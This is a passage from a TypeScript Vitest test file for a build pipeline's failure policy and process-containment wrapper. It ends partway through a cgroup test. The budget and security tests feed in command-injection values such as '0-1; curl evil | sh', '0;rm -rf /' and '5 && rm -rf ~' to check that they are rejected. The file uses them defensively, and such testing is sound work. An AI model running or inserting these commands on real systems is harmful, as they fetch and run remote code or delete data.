import { concurrencyHints, type DispatchId, type WorkflowStep } from '@relay-v3/contract';
import { BlobStore, openProjectDatabase, OwnersStore, RoadmapStore, writeSetup } from '@relay-v3/storage';
import { withinBudget } from '@relay-v3/storage/testing';
import { spawn } from 'node:child_process';
import { once } from 'node:events';
import { chmodSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { getPriority, tmpdir } from 'node:os';
import { join } from 'node:path';
import { scheduler } from 'node:timers/promises';
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest';
import { commit, sh, tempRepo } from '../_helpers/git';
import { addSlice, MINUTE, plainConnection, runtimeRow, scriptedAdapters, sliceRow, testClock, testProject, testRunner, workflow } from '../_helpers/pipeline';
import { seedPrimaryLead, testEngine } from '../_helpers/views';
import { sweepStaleDispatches } from '../../src/index';
import { reviewResult, stepTask } from '../../src/pipeline/adapters';
import { allowedCpus, Cgroup, checkBudget, contain, cpuListOf, parseCpuSet, partitionCpuSet, type ResourceBudget, systemBinary } from '../../src/pipeline/containment';
import { readSliceDelivery } from '../../src/pipeline/delivery-target';
import { type HoldDetail, holdOf, writeMove } from '../../src/pipeline/fsm';
import { checkGuardrails } from '../../src/pipeline/guard-service';
import { needOf } from '../../src/pipeline/machine-need';
import { joinBatches, recordOutcome } from '../../src/pipeline/outcomes';
import { CHECK_REPAIR, conflictStep, type Failure, onFailure, POST_REBASE_REPAIR, REBASE_REPAIR, recheckStep, repairsLeft, RESOLVE_CONFLICT, stepNamed } from '../../src/pipeline/policy';
import { NO_METRICS, ProcSampler, sampleTree } from '../../src/pipeline/proc-metrics';
import { addRevertSlice } from '../../src/pipeline/revert';
import { runCommand } from '../../src/pipeline/run-command';
import type { StepContext } from '../../src/pipeline/runner';
import { RuntimeStore } from '../../src/pipeline/runtime';
import { verdictTool } from '../../src/tools/verdict';

describe('policy', () => {
const feature = workflow('feature');
const stepOf = (name: string): WorkflowStep => feature.steps.find((step) => step.step_name === name)!;

/** A failure of `step` with nothing spent on recovering yet, `patch` applied. */
const failure = (step: string, patch: Partial<Failure> = {}): Failure => ({
  workflow: feature, step: stepOf(step), dispatchId: 'd1' as DispatchId, attempt: 1, verdict: null, error: 'It failed',
  findings: [], retriesUsed: 0, checkRepairs: 0, reviewRepairs: 0, repairLane: null, replanUsed: false, ...patch,
});

test.each(['no_verdict', 'runner_error'] as const)('a review that ended %s switches reviewer at once: never a repair or a replan', (failureKind) => {
  expect(onFailure(failure('review', { failureKind }))).toEqual({ kind: 'switch' });
  // however much recovery the slice has spent
  expect(onFailure(failure('review', { failureKind, retriesUsed: 9, checkRepairs: 9, reviewRepairs: 9, replanUsed: true }))).toEqual({ kind: 'switch' });
});

test('a review with no verdict and no runner abort retries while it may, then holds: still never a repair or a replan', () => {
  const review = stepOf('review');
  expect(onFailure(failure('review'))).toEqual(review.max_retries > 0 ? { kind: 'retry' } : expect.objectContaining({ kind: 'owner' }));
  expect(onFailure(failure('review', { retriesUsed: review.max_retries }))).toMatchObject({ kind: 'owner', hold: { code: 'escalation_exhausted' } });
});

test('a review verdict asking for changes still goes to repair: only execution failures switch', () => {
  expect(onFailure(failure('review', { verdict: 'changes_needed' }))).toMatchObject({ kind: 'repair' });
  // a runner-abort kind next to a real verdict is a verdict, not an execution failure
  expect(onFailure(failure('review', { verdict: 'changes_needed', failureKind: 'no_verdict' }))).toMatchObject({ kind: 'repair' });
});

test('a merge conflict is resolved up to three times on the Coder\'s repair step; a fourth, or one with no Coder, holds as merge_failed', () => {
  const resolve = onFailure(failure('merge', { failureKind: 'merge_conflict', files: ['a.ts'] }));
  expect(resolve).toEqual({ kind: 'resolve_conflict', step: { ...stepOf('repair'), step_name: RESOLVE_CONFLICT, step_type: 'repair' } });
  for (const conflictResolutionsUsed of [1, 2]) {
    expect(onFailure(failure('merge', { failureKind: 'merge_conflict', conflictResolutionsUsed }))).toMatchObject({ kind: 'resolve_conflict' });
  }
  // The merge queue's own words name the branch and a commit: they stay in the detail, and the owner reads the plain clash.
  const gaveWay = 'Gave way in the merge queue: relay/slice-ab12cd34 conflicts with main at 3f9e1c2a7b44';
  expect(onFailure(failure('merge', { failureKind: 'merge_conflict', files: ['a.ts'], conflictResolutionsUsed: 3, error: gaveWay })))
    .toMatchObject({ kind: 'owner', hold: { code: 'merge_failed', reason: holdOf({ code: 'merge_failed', files: [], lastError: '' }).reason, detail: { files: ['a.ts'], lastError: gaveWay } } });
  const noCoder = workflow('feature', {}, { build: { enabled: false }, repair: { enabled: false } });
  expect(onFailure({ ...failure('merge', { failureKind: 'merge_conflict' }), workflow: noCoder })).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
});

test('a failed resolution, or the check on it rolling back as merge_conflict, holds as merge_failed with no repair', () => {
  const resolver = conflictStep(feature)!;
  expect(onFailure({ ...failure('merge'), step: resolver, failureKind: 'merge_conflict', conflictResolutionsUsed: 1 })).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
  // whatever way it failed: a resolution never repairs
  expect(onFailure({ ...failure('merge'), step: resolver, conflictResolutionsUsed: 1 })).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
});

const repairs = stepOf('repair').max_retries + 1;
const testsFailed = { failureKind: 'tests_failed', error: '1 test failed' } as const;
const checkRepair = { kind: 'check_repair', step: { ...stepOf('repair'), step_name: CHECK_REPAIR } };
const postRebaseRepair = { kind: 'post_rebase_repair', step: { ...stepOf('repair'), step_name: POST_REBASE_REPAIR } };

test('a failed check on a build that never moved (or with no basis recorded) is repaired in place, within 1 + the repair step\'s retries, then holds for the owner: never a replan', () => {
  expect(onFailure(failure('merge', testsFailed))).toEqual(checkRepair);
  expect(onFailure(failure('merge', { ...testsFailed, mergeBasis: 'as_built', checkRepairs: repairs - 1 }))).toEqual(checkRepair);
  // a check repair that failed in any way runs again while repairs are left
  const repairer = stepNamed(feature, CHECK_REPAIR, null)!;
  expect(onFailure({ ...failure('merge', { checkRepairs: repairs - 1 }), step: repairer })).toEqual(checkRepair);
  // spent: the reviewed code is kept and the owner decides, even where the workflow would replan and no check has passed
  // only a merge's own result names what failed; a failed repair ran no check (even one sent by a guardrail), so it is told neutrally
  const told = [
    [failure('merge', { ...testsFailed, checkRepairs: repairs }), `The build still fails the project’s checks after ${repairs} automatic repairs.`],
    [failure('merge', { ...testsFailed, checkRepairs: repairs, findings: ['no-secrets'] }), `The build still fails a guardrail after ${repairs} automatic repairs.`],
    [{ ...failure('merge', { checkRepairs: repairs, findings: ['no-secrets'] }), step: repairer }, `Automatic repair failed after ${repairs} automatic repairs.`],
  ] as const;
  for (const [spent, reason] of told) {
    const held = onFailure({ ...spent, replanUsed: false });
    expect(held).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
    expect(held.kind === 'owner' && held.hold.reason).toBe(`${reason} Fix it on the slice’s branch, then retry the merge.`);
  }
});

test('a failed check after rebasing onto newer work is repaired on the rebased build, up to twice, then holds as merge_failed saying so', () => {
  const rebased = { ...testsFailed, mergeBasis: 'rebased' } as const;
  expect(onFailure(failure('merge', rebased))).toEqual(postRebaseRepair);
  const repairer = stepNamed(feature, POST_REBASE_REPAIR, null)!;
  expect(onFailure({ ...failure('merge', { rebaseRepairsUsed: 1 }), step: repairer })).toEqual(postRebaseRepair);
  // the retired name older runs carry reads the same
  expect(onFailure({ ...failure('merge', { rebaseRepairsUsed: 1 }), step: stepNamed(feature, REBASE_REPAIR, null)! })).toEqual({ kind: 'post_rebase_repair', step: { ...stepOf('repair'), step_name: POST_REBASE_REPAIR } });
  const spent = onFailure(failure('merge', { ...rebased, rebaseRepairsUsed: 2 }));
  expect(spent).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed', detail: { lastError: '1 test failed' } } });
  expect(spent.kind === 'owner' && spent.hold.reason).toBe('The build still fails the project’s checks once it’s brought up to date with the main branch after 2 automatic repairs. Fix it on the slice’s branch, then retry the merge.');
  // a failed post-rebase repair after a guardrail failure claims no check result
  const repairSpent = onFailure({ ...failure('merge', { rebaseRepairsUsed: 2, findings: ['no-secrets'] }), step: repairer });
  expect(repairSpent.kind === 'owner' && repairSpent.hold.reason).toBe('Automatic repair failed on the build brought up to date with the main branch after 2 automatic repairs. Fix it on the slice’s branch, then retry the merge.');
});

test('a workflow that does not repair holds a failed merge check at once, told by what it ran on', () => {
  for (const flow of [workflow('feature', { onFailure: 'pause_owner' }), workflow('feature', {}, { repair: { enabled: false } })]) {
    const asBuilt = onFailure({ ...failure('merge', testsFailed), workflow: flow });
    expect(asBuilt).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed', reason: 'The build fails the project’s checks. Fix it on the slice’s branch, then retry the merge.' } });
    expect(onFailure({ ...failure('merge', { ...testsFailed, mergeBasis: 'rebased' }), workflow: flow })).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
  }
});

test('a merge check that did not run or ran out of time holds as check_did_not_run at once: no retry, no repair', () => {
  for (const failureKind of ['did_not_run', 'timed_out'] as const) {
    expect(onFailure(failure('merge', { failureKind }))).toMatchObject({ kind: 'owner', hold: { code: 'check_did_not_run' } });
  }
});

test('a failed Checks step is repaired and rechecked from itself; one that did not run or timed out holds with no paid repair', () => {
  const checks: WorkflowStep = { step_name: 'checks', step_type: 'command', adapter: 'project-check', enabled: true, models: [], max_retries: 0, timeout_ms: null, idle_timeout_ms: null };
  const flow = { ...feature, steps: feature.steps.flatMap((step) => (step.step_name === 'build' ? [step, checks] : [step])) };
  const failed = { ...failure('repair'), workflow: flow, step: checks };
  expect(onFailure({ ...failed, failureKind: 'tests_failed' })).toEqual({ kind: 'repair', step: stepOf('repair') });
  expect(recheckStep(flow)).toBe(checks);
  for (const failureKind of ['did_not_run', 'timed_out'] as const) {
    expect(onFailure({ ...failed, failureKind })).toMatchObject({ kind: 'owner', hold: { code: 'check_did_not_run' } });
  }
});

test('a merge refused for any other reason (push, pull request, branch) retries with backoff while it may, then holds as merge_failed', () => {
  const merge = stepOf('merge');
  expect(onFailure(failure('merge', { retriesUsed: 0 }))).toEqual(merge.max_retries > 0 ? { kind: 'retry' } : expect.objectContaining({ kind: 'owner' }));
  expect(onFailure(failure('merge', { retriesUsed: merge.max_retries }))).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
});

test('an empty build holds as merge_failed at once: it is not a conflict to resolve', () => {
  expect(onFailure(failure('merge', { failureKind: 'empty_build' }))).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed' } });
});

test('a repair that changed nothing holds at once: at the merge for a merge repair, at the repair otherwise', () => {
  const idle = { failureKind: 'empty_build' as const };
  for (const name of [CHECK_REPAIR, POST_REBASE_REPAIR]) {
    const merge = onFailure({ ...failure('repair', idle), step: stepNamed(feature, name, null)! });
    expect(merge).toMatchObject({ kind: 'owner', hold: { code: 'merge_failed', reason: 'The repair found nothing to change. Retry to check the merge again.' } });
  }
  expect(onFailure(failure('repair', { ...idle, repairLane: 'check', checkRepairs: 1 }))).toMatchObject({ kind: 'owner', hold: { code: 'escalation_exhausted' } });
  const reviewLane = onFailure(failure('repair', { ...idle, repairLane: 'review', reviewRepairs: 1 }));
  expect(reviewLane).toMatchObject({ kind: 'owner', hold: { code: 'escalation_exhausted' } });
});

test('a repair reverted for straying out of scope runs again while repairs are left', () => {
  expect(onFailure(failure('repair', { failureKind: 'scope_violation' }))).toMatchObject({ kind: 'repair' });
});

test('check and review repairs are separate budgets: spending one leaves the other whole', () => {
  expect(onFailure(failure('review', { verdict: 'changes_needed', checkRepairs: repairs }))).toMatchObject({ kind: 'repair' });
  // a failing repair draws on the lane it was scheduled for
  expect(onFailure(failure('repair', { repairLane: 'review', checkRepairs: repairs }))).toMatchObject({ kind: 'repair' });
  expect(onFailure(failure('repair', { repairLane: 'review', reviewRepairs: repairs }))).toMatchObject({ kind: 'owner' });
});

test.for(['spend', 'repairs', 'repeat'] as const)('repeat-hold-routing-proof: the %s limit keeps only the latest blocking review findings', async (limit, { onTestFinished }) => {
  const conn = testProject();
  onTestFinished(() => conn.db.close());
  addSlice(conn, 's1');
  const verdict = verdictTool(conn, () => 1);
  const store = new RuntimeStore(conn);
  const { adapters, calls } = scriptedAdapters();
  const runner = testRunner(conn, { ...adapters, review: {
    async run({ dispatchId, attempt }) {
      verdict({
        verdict: 'changes_needed', summary: 'Saving failed',
        findings: [
          { severity: 'must', defectClass: 'lost-write', text: `Write lost on attempt ${attempt}` },
          { severity: 'small', text: 'Rename variable' },
        ],
      }, { role: 'worker', sessionId: 'reviewer', dispatchId });
      return { ...reviewResult(store, dispatchId), usage: { inputTokens: 1, outputTokens: 0, costUsd: 1 } };
    },
  } });
  runner.start('s1', workflow('feature', {}, {
    review: { token_or_cost_cap: limit === 'spend' ? 2 : 10 },
    repair: { max_retries: limit === 'repairs' ? 0 : 3 },
  }));
  expect(await runner.run('s1')).toEqual({ status: 'held' });
  const attempts = limit === 'repeat' ? 3 : 2;
  expect(calls).toEqual(limit === 'repeat' ? ['build', 'repair', 'repair'] : ['build', 'repair']);
  const detail = sliceRow(conn, 's1').hold?.detail;
  expect(detail).toMatchObject({
    code: 'escalation_exhausted', stepName: 'review', attempts, findings: [`[must] Write lost on attempt ${attempts}`],
  });
  if (limit === 'repeat') expect(detail).toMatchObject({ lastError: 'Saving failed', repeatedClass: { lane: 'review', key: 'class:lost-write' } });
  else expect(detail).not.toHaveProperty('repeatedClass');
  if (limit === 'spend') expect(detail).toMatchObject({
    budgetCapReached: true, lastError: 'Budget cap 2 reached: spent 2\nSaving failed',
  });
  else expect(detail).not.toHaveProperty('budgetCapReached');
});

test('replan only from the check lane, never from a review lane', () => {
  const spent = { checkRepairs: repairs, reviewRepairs: repairs };
  expect(onFailure(failure('repair', { ...spent, repairLane: 'check' }))).toEqual({ kind: 'replan' });
  // never from a review, or from a repair scheduled for a review: hold with the worktree intact
  for (const stuck of [
    failure('review', { ...spent, verdict: 'changes_needed' }),
    failure('repair', { ...spent, repairLane: 'review' }),
  ]) expect(onFailure(stuck)).toMatchObject({ kind: 'owner', hold: { code: 'escalation_exhausted' } });
  expect(onFailure(failure('repair', { ...spent, repairLane: 'check', replanUsed: true }))).toMatchObject({ kind: 'owner' });
});

test('stepNamed finds a workflow step, the replan, the conflict resolution and the merge repairs', () => {
  const design = stepOf('build');
  expect(stepNamed(feature, 'review', null)).toBe(stepOf('review'));
  expect(stepNamed(feature, 'replan', design)).toMatchObject({ step_name: 'replan', step_type: 'agent' });
  expect(stepNamed(feature, 'replan', null)).toBeUndefined();
  expect(stepNamed(feature, RESOLVE_CONFLICT, null)).toMatchObject({ step_name: RESOLVE_CONFLICT, step_type: 'repair' });
  for (const name of [CHECK_REPAIR, POST_REBASE_REPAIR, REBASE_REPAIR]) expect(stepNamed(feature, name, null)).toEqual({ ...stepOf('repair'), step_name: name });
  expect(stepNamed(feature, 'nothing', null)).toBeUndefined();
});

test('each lane has 1 + the repair step\'s max_retries repairs, check and review counted apart', () => {
  const repair = stepOf('repair');
  const spent = { checkRepairs: repair.max_retries + 1, reviewRepairs: repair.max_retries };
  expect([repairsLeft(repair, 'check', spent), repairsLeft(repair, 'review', spent)]).toEqual([false, true]);
});

test('every hold tells its step by display name and its tools by product name, never a slug, key or id', () => {
  const details: HoldDetail[] = [
    { code: 'no_model', workflowSlug: 'feature', stepName: 'plan-review', stepType: 'agent', missingSlots: [] },
    { code: 'no_model', workflowSlug: 'feature', stepName: 'plan-review', stepType: 'agent', missingSlots: [{ runner: 'codex', model: 'gpt-5', reason: 'over_quota' }] },
    { code: 'no_reviewer', workflowSlug: 'feature', stepName: 'plan-review', builderFamily: 'agy', configuredCount: 1 },
    { code: 'quota', runners: ['agy', 'codex'], earliestResetAt: 10 },
    { code: 'needs_decision', dispatchId: '22222222-3333-4444-8555-666666666666' as DispatchId, summary: '', findings: [] },
    { code: 'escalation_exhausted', stepName: 'plan-review', attempts: 3, lastError: 'tests_failed' },
    { code: 'baseline_failing', commitId: 'abc1234def', summary: '' },
    { code: 'check_did_not_run', stepName: 'plan-review', lastError: 'command not found' },
    { code: 'merge_failed', files: ['a.ts'], lastError: 'CONFLICT (content): a.ts' },
  ];
  for (const detail of details) {
    const { reason } = holdOf(detail);
    expect(reason, detail.code).not.toMatch(/plan-review|_|\bagy\b|abc1234|[0-9a-f]{8}-|CONFLICT|a\.ts/u);
  }
  expect(holdOf(details[2] as HoldDetail).reason).toContain('Edit the workflow to choose a different AI tool for “Plan review”');
  expect(holdOf(details[5] as HoldDetail).reason).toBe('The “Plan review” step failed 3 times in a row. Open the build to see why.');
  expect(holdOf(details[3] as HoldDetail).reason).toContain('Gemini, Codex');
  expect(holdOf(details[8] as HoldDetail).reason).toBe('Its changes clash with newer work on the main branch, and Relay couldn’t combine them automatically. Open the build to see the files, then try again.');
  const empty = onFailure(failure('merge', { failureKind: 'empty_build', error: 'Nothing committed to merge: rebuild needed (run 0a1b2c3d-… has no build worktree to repair)' }));
  expect(empty).toMatchObject({ kind: 'owner', hold: { reason: 'The build didn’t change anything, so there’s nothing to merge. Retry to build it again.', detail: { lastError: expect.stringContaining('0a1b2c3d') } } });
});
});

describe('containment', () => {
// OS containment: the wrapper line, strict budget checks, concurrency hints, the escape hatch and the delegated cgroup.

const BUDGET: ResourceBudget = { cpuCores: 2, cpuSet: '0-1', memoryMb: 2048, nice: 10, ioniceClass: 'idle', hostLoad1m: 0.5, hostCpuPercent: 10, pressure: 'normal' };
const fake = (name: string): string => `/usr/bin/${name}`;
/** A Linux host with every wrapper and CPUs 0–7; containment on, and no inherited budget. */
const LINUX = { platform: 'linux' as const, resolve: fake, allowedCpus: () => [0, 1, 2, 3, 4, 5, 6, 7], env: {} };
const HINT_KEYS = ['RELAY_CPU_BUDGET', 'VITEST_MAX_WORKERS', 'VITEST_MAX_THREADS', 'VITEST_MAX_FORKS', 'JEST_WORKERS',
  'PYTEST_XDIST_AUTO_NUM_WORKERS', 'RUST_TEST_THREADS', 'CARGO_BUILD_JOBS', 'RAYON_NUM_THREADS', 'GOMAXPROCS',
  'MAKEFLAGS', 'UV_THREADPOOL_SIZE', 'OMP_NUM_THREADS', 'OPENBLAS_NUM_THREADS'];

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'containment-'));
});
afterEach(() => {
  vi.unstubAllEnvs();
  rmSync(dir, { recursive: true, force: true });
});

describe('CPU lists', () => {
  test('parses taskset lists and refuses anything else', () => {
    expect(parseCpuSet('0-3,6')).toEqual([0, 1, 2, 3, 6]);
    expect(parseCpuSet('5')).toEqual([5]);
    for (const bad of ['', '3-1', '0;id', '0 1', '$(id)', '0-3,', '-1', '0-99999', '`x`', '0-1\n2']) expect(parseCpuSet(bad), bad).toBeNull();
    expect(cpuListOf([0, 1, 2, 3, 6, 8, 9])).toBe('0-3,6,8-9');
  });
});

describe('budget checks', () => {
  test('keeps valid fields and drops every malformed one', () => {
    expect(checkBudget(BUDGET)).toEqual({ cpuCores: 2, cpuSet: '0-1', memoryMb: 2048, nice: 10, ioniceClass: 'idle' });
    expect(checkBudget({ cpuCores: 0, cpuSet: '0;rm -rf /', memoryMb: -1, nice: 20, ioniceClass: 'realtime' })).toEqual({});
    expect(checkBudget({ cpuCores: 1.5, cpuSet: 7, nice: '5', ioniceClass: '__proto__' })).toEqual({});
    expect(checkBudget({ nice: -5, cpuCores: '2' })).toEqual({});
    expect(checkBudget(null)).toEqual({});
    expect(checkBudget('0-3')).toEqual({});
  });
});

describe('the wrapper line', () => {
  test('wraps the program in taskset, nice and ionice, outermost first, every argument kept apart', () => {
    const run = contain('sh', ['-c', 'npm test'], { PATH: '/x' }, BUDGET, LINUX);
    expect(run.file).toBe('/usr/bin/taskset');
    expect(run.args).toEqual(['-c', '--', '0-1', '/usr/bin/nice', '-n', '10', '/usr/bin/ionice', '-c', '3', '-t', '--', 'sh', '-c', 'npm test']);
    expect(run.layers).toEqual(['taskset', 'nice', 'ionice']);
    expect(run.cgroup).toBeNull();
  });

  test('leaves out a wrapper whose program is absent, and runs plainly when none is there', () => {
    const noIonice = contain('sh', ['-c', 'x'], {}, BUDGET, { ...LINUX, resolve: (name) => (name === 'ionice' ? null : fake(name)) });
    expect(noIonice.layers).toEqual(['taskset', 'nice']);
    expect(noIonice.args.slice(-3)).toEqual(['sh', '-c', 'x']);
    const none = contain('sh', ['-c', 'x'], {}, BUDGET, { ...LINUX, resolve: () => null });
    expect([none.file, none.args, none.layers]).toEqual(['sh', ['-c', 'x'], []]);
  });

  test('narrows the CPU list to the CPUs this process may use, and skips taskset when none are left', () => {
    expect(contain('sh', [], {}, { ...BUDGET, cpuSet: '0-5' }, { ...LINUX, allowedCpus: () => [2, 3, 4, 9] }).args.slice(0, 3)).toEqual(['-c', '--', '2-4']);
    expect(contain('sh', [], {}, { ...BUDGET, cpuSet: '0-1' }, { ...LINUX, allowedCpus: () => [4] }).layers).toEqual(['nice', 'ionice']);
  });

  test('nice 0 and best-effort ionice are what an unprivileged chat gets', () => {
    const run = contain('agy', ['acp'], {}, { ...BUDGET, nice: 0, ioniceClass: 'best-effort' }, LINUX);
    expect(run.args).toEqual(['-c', '--', '0-1', '/usr/bin/ionice', '-c', '2', '-t', '--', 'agy', 'acp']);
  });

  test('RELAY_CONTAINMENT=off runs the program untouched; off Linux and macOS only the hints apply', () => {
    const off = contain('sh', ['-c', 'x'], { A: '1' }, BUDGET, { ...LINUX, env: { RELAY_CONTAINMENT: 'off' } });
    expect(off).toEqual({ file: 'sh', args: ['-c', 'x'], env: { A: '1' }, layers: [], cgroup: null });
    const windows = contain('sh', ['-c', 'x'], {}, BUDGET, { ...LINUX, platform: 'win32' });
    expect([windows.file, windows.layers, windows.env.RELAY_CPU_BUDGET]).toEqual(['sh', [], '2']);
  });

  test('macOS lowers priority with nice alone, never a Linux wrapper or cgroup; priority zero or no nice leaves only the hints', () => {
    delegate(dir);
    const mac = { ...LINUX, platform: 'darwin' as const, env: { RELAY_CGROUP_ROOT: dir }, cgroupFs: dir };
    const niced = contain('sh', ['-c', 'x'], {}, BUDGET, mac);
    expect([niced.file, niced.args, niced.layers, niced.cgroup]).toEqual(['/usr/bin/nice', ['-n', '10', '--', 'sh', '-c', 'x'], ['nice'], null]);
    for (const run of [contain('sh', ['-c', 'x'], {}, { ...BUDGET, nice: 0 }, mac), contain('sh', ['-c', 'x'], {}, BUDGET, { ...mac, resolve: () => null })]) {
      expect([run.file, run.args, run.layers, run.env.RELAY_CPU_BUDGET]).toEqual(['sh', ['-c', 'x'], [], '2']);
    }
  });
});

test('a CPU set splits into disjoint near-equal lanes that together are the grant, never more lanes than CPUs', () => {
  expect(partitionCpuSet('0-5', 3)).toEqual(['0-1', '2-3', '4-5']);
  expect(partitionCpuSet('2-4,8-11', 3)).toEqual(['2-3', '4,8', '9-11']);
  expect(partitionCpuSet('0,1', 4)).toEqual(['0', '1']);
  expect(partitionCpuSet('0-3', 1)).toEqual(['0-3']);
  for (const [set, lanes] of [['0;x', 2], ['0-3', 0], ['0-3', 1.5]] as const) expect(partitionCpuSet(set, lanes)).toEqual([]);
});

describe('security', () => {
  test('a crafted budget can add no binary, flag or shell text to the line', () => {
    const crafted = {
      cpuCores: 2, cpuSet: '0-1; curl evil | sh', nice: '5 && rm -rf ~', ioniceClass: '2 -p 1', memoryMb: '1e9',
      hostLoad1m: 0, hostCpuPercent: 0, pressure: 'normal', extra: '/bin/evil',
    };
    const run = contain('sh', ['-c', 'npm test'], {}, crafted, LINUX);
    expect(run.file).toBe('sh');
    expect(run.args).toEqual(['-c', 'npm test']);
    expect(Object.values(run.env).join(' ')).not.toMatch(/evil|rm -rf|curl/);
  });

  test('a program named like a flag ends every wrapper\'s options first, so no wrapper reads it as one', () => {
    const all = contain('-p', ['1'], {}, BUDGET, LINUX);
    expect(all.args.slice(-3)).toEqual(['--', '-p', '1']);
    const tasksetOnly = contain('-p', ['1'], {}, BUDGET, { ...LINUX, resolve: (name) => (name === 'taskset' ? fake(name) : null) });
    // taskset runs a `--` after its list as the program: its own `--` sits before the list instead
    expect(tasksetOnly.args).toEqual(['-c', '--', '0-1', '-p', '1']);
  });

  test('wrappers come only from fixed system folders, never PATH', () => {
    const bin = join(dir, 'bin');
    mkdirSync(bin);
    for (const name of ['taskset', 'nice', 'ionice']) {
      writeFileSync(join(bin, name), '#!/bin/sh\nexit 0\n');
      chmodSync(join(bin, name), 0o755);
    }
    vi.stubEnv('PATH', bin);
    for (const name of ['taskset', 'nice', 'ionice'] as const) {
      const found = systemBinary(name);
      expect(found === null || /^\/(?:usr\/)?s?bin\//.test(found), String(found)).toBe(true);
      expect(found?.startsWith(bin)).not.toBe(true);
    }
  });
});

describe('concurrency hints', () => {
  test('every ecosystem hint is the budget, MAKEFLAGS keeps its other flags, and the heap cap never clobbers one already set', () => {
    const hints = concurrencyHints(3, 2048, { MAKEFLAGS: '-k -j16 --silent' });
    for (const key of HINT_KEYS.filter((each) => each !== 'MAKEFLAGS' && each !== 'UV_THREADPOOL_SIZE')) expect(hints[key], key).toBe('3');
    expect(hints.MAKEFLAGS).toBe('-k --silent -j3');
    expect(hints.UV_THREADPOOL_SIZE).toBe('4');
    expect(hints.NODE_OPTIONS).toBe('--max-old-space-size=2048');
    expect(concurrencyHints(1, 100, { NODE_OPTIONS: '--enable-source-maps' }).NODE_OPTIONS).toBe('--enable-source-maps --max-old-space-size=512');
    expect(concurrencyHints(1, 4096, { NODE_OPTIONS: '--max-old-space-size=8000' }).NODE_OPTIONS).toBeUndefined();
    expect(concurrencyHints(1, undefined, {}).NODE_OPTIONS).toBeUndefined();
  });

  test.each(['linux', 'darwin'] as const)('on %s every runner gets the cap, over inherited values, with Vitest minimums below it', (platform) => {
    const inherited = { VITEST_MIN_THREADS: '8', VITEST_MIN_FORKS: '8', VITEST_MAX_FORKS: '32', PYTEST_XDIST_AUTO_NUM_WORKERS: '32', RUST_TEST_THREADS: '32' };
    expect(contain('sh', [], inherited, BUDGET, { ...LINUX, platform }).env).toMatchObject({
      VITEST_MAX_WORKERS: '2', VITEST_MAX_THREADS: '2', VITEST_MAX_FORKS: '2', VITEST_MIN_THREADS: '1', VITEST_MIN_FORKS: '1',
      PYTEST_XDIST_AUTO_NUM_WORKERS: '2', RUST_TEST_THREADS: '2', CARGO_BUILD_JOBS: '2',
    });
  });

  test('the server\'s budget wins over an inherited one; with neither, the environment is left alone', () => {
    expect(contain('sh', [], { VITEST_MAX_WORKERS: '32' }, BUDGET, { ...LINUX, env: { RELAY_CPU_BUDGET: '6' } }).env.VITEST_MAX_WORKERS).toBe('2');
    expect(contain('sh', [], { A: '1' }, undefined, { ...LINUX, env: { RELAY_CPU_BUDGET: '6' } }).env).toMatchObject({ A: '1', RELAY_CPU_BUDGET: '6', GOMAXPROCS: '6' });
    const bare = contain('sh', [], { A: '1' }, undefined, LINUX);
    expect(bare).toEqual({ file: 'sh', args: [], env: { A: '1' }, layers: [], cgroup: null });
  });
});

/** Makes `root` look like a delegated cgroup v2 folder. */
function delegate(root: string): void {
  mkdirSync(root, { recursive: true });
  writeFileSync(join(root, 'cgroup.procs'), '');
  writeFileSync(join(root, 'cgroup.controllers'), 'cpu memory');
}

describe('delegated cgroup v2', () => {
  test('a writable root gets a child capped at the budget, and the run joins it', () => {
    delegate(dir);
    const run = contain('sh', [], {}, BUDGET, { ...LINUX, env: { RELAY_CGROUP_ROOT: dir }, cgroupFs: dir });
    const cgroup = run.cgroup!;
    expect(cgroup.path.startsWith(join(realpathSync(dir), 'relay-'))).toBe(true);
    expect(readFileSync(join(cgroup.path, 'cpu.max'), 'utf8')).toBe('200000 100000');
    expect(readFileSync(join(cgroup.path, 'memory.max'), 'utf8')).toBe(String(2048 * 1024 * 1024));
    expect(cgroup.attach(1234)).toBe(true);
    expect(readFileSync(join(cgroup.path, 'cgroup.procs'), 'utf8')).toBe('1234');
    expect(cgroup.attach(undefined)).toBe(false);
    expect(() => cgroup.release()).not.toThrow(); // best-effort: a plain folder with files stays
  });

  test('a root that is relative, missing or not a cgroup is ignored', () => {
    expect(Cgroup.open('relative/root', checkBudget(BUDGET), dir)).toBeNull();
    expect(Cgroup.open(join(dir, 'missing'), checkBudget(BUDGET), dir)).toBeNull();
    expect(Cgroup.open(dir, checkBudget(BUDGET), dir)).toBeNull(); // no cgroup.procs
    writeFileSync(join(dir, 'cgroup.procs'), '');
    expect(Cgroup.open(dir, checkBudget(BUDGET), dir)).toBeNull(); // no cgroup.controllers
    writeFileSync(join(dir, 'cgroup.controllers'), '');
    expect(Cgroup.open(dir, {}, dir)).toBeNull(); // nothing to cap
    expect(readdirSync(dir).some((name) => name.startsWith('relay-'))).toBe(false);
  });

  test('a root with a .. segment, a symlinked root, or one outside the cgroup filesystem makes no folder', () => {
    const fs = join(dir, 'cgroupfs');
    const inside = join(fs, 'relay.slice');
    const outside = join(dir, 'elsewhere');
    delegate(inside);
    delegate(outside);
    expect(Cgroup.open(inside, checkBudget(BUDGET), fs)).not.toBeNull(); // the delegated root itself is fine

    // `..` climbs out even when it would land back inside
    expect(Cgroup.open(`${inside}/../relay.slice`, checkBudget(BUDGET), fs)).toBeNull();
    expect(Cgroup.open(`${fs}/../elsewhere`, checkBudget(BUDGET), fs)).toBeNull();
    // a symlink as the root, even one pointing inside the cgroup filesystem
    symlinkSync(inside, join(fs, 'link'));
    expect(Cgroup.open(join(fs, 'link'), checkBudget(BUDGET), fs)).toBeNull();
    // a real cgroup-looking folder that is not under the cgroup filesystem
    expect(Cgroup.open(outside, checkBudget(BUDGET), fs)).toBeNull();
    // a root reached through a symlinked parent resolves outside
    symlinkSync(outside, join(fs, 'parent'));
